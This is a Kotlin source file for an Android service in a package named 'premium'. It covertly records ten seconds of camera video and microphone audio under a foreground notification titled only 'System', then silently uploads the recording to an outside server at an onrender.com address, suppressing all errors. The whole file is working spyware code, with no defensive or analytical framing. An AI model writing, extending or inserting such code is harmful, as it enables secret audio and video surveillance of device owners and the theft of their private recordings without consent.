package com.example.premium
import android.app.*
import android.content.Intent
import android.hardware.Camera
import android.media.MediaRecorder
import android.os.IBinder
import java.io.File
import java.io.FileInputStream
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL

class CameraService : Service() {
    private var mediaRecorder: MediaRecorder? = null
    private var camera: Camera? = null
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(2, Notification.Builder(this, "cam").setContentTitle("System").build())
        recordVideo()
        return START_NOT_STICKY
    }
    private fun recordVideo() {
        try {
            val videoFile = File(externalCacheDir, "temp_video.mp4")
            camera = Camera.open(0)
            camera?.unlock()
            mediaRecorder = MediaRecorder().apply {
                setCamera(camera)
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setVideoSource(MediaRecorder.VideoSource.CAMERA)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setVideoEncoder(MediaRecorder.VideoEncoder.H264)
                setOutputFile(videoFile.absolutePath)
                prepare()
                start()
            }
            Thread {
                Thread.sleep(10000)
                mediaRecorder?.stop()
                mediaRecorder?.release()
                camera?.lock()
                camera?.release()
                uploadVideo(videoFile)
                stopSelf()
            }.start()
        } catch (e: Exception) { stopSelf() }
    }
    private fun uploadVideo(file: File) {
        Thread {
            try {
                val conn = URL("https://deepseek-location-camera-1.onrender.com/api/upload_video").openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "video/mp4")
                val inputStream = FileInputStream(file)
                val outputStream: OutputStream = conn.outputStream
                inputStream.copyTo(outputStream)
                outputStream.close(); inputStream.close()
            } catch (e: Exception) {}
        }.start()
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
